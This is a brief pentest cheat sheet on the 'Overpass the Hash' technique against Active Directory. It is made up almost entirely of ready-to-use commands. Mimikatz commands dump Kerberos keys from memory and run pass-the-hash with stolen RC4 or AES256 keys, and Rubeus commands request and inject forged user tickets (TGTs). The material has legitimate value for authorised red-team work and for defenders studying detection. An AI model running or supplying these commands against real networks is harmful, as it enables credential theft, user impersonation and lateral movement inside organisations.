Also known as Pass the Key, using NTLM to forge the user TGT, which can be use to request TGS to resources. Requirements to perform technique
- Kerberos keys (`AES256_HMAC` and `RC4_HMAC`)

(mimikatz - privileged) Extracting Kerberos keys
```
sekurlsa::ekeys
```
(mimikatz - privileged) Overpass the hash (`RC4_HMAC`)
```
sekurlsa::pth /domain:<DOMAIN> /user:<USERNAME> /ntlm:<RC4_HMAC>
```
(mimikatz - privileged) Overpass the hash (`AES256_HMAC`)
```
sekurlsa::pth /domain:<DOMAIN> /user:<USERNAME> /aes256:<AES256_HMAC>
```
(Rubeus) Overpass the hash (`RC4_HMAC`) - returns a TGT
```
Rubeus.exe asktgt /domain:<DOMAIN> /user:<USERNAME> /rc4:<RC4_HMAC> /nowrap
```
(Rubeus) Overpass the hash (`AES256_HMAC`) - returns a TGT
```
Rubeus.exe asktgt /domain:<DOMAIN> /user:<USERNAME> /aes256:<AES256_HMAC> /nowrap
```
# Importing
(Rubeus) Perform OverPass the hash + importing
```
Rubeus.exe asktgt /domain:<DOMAIN> /user:<USERNAME> /rc4:<RC4_HMAC> /ptt
```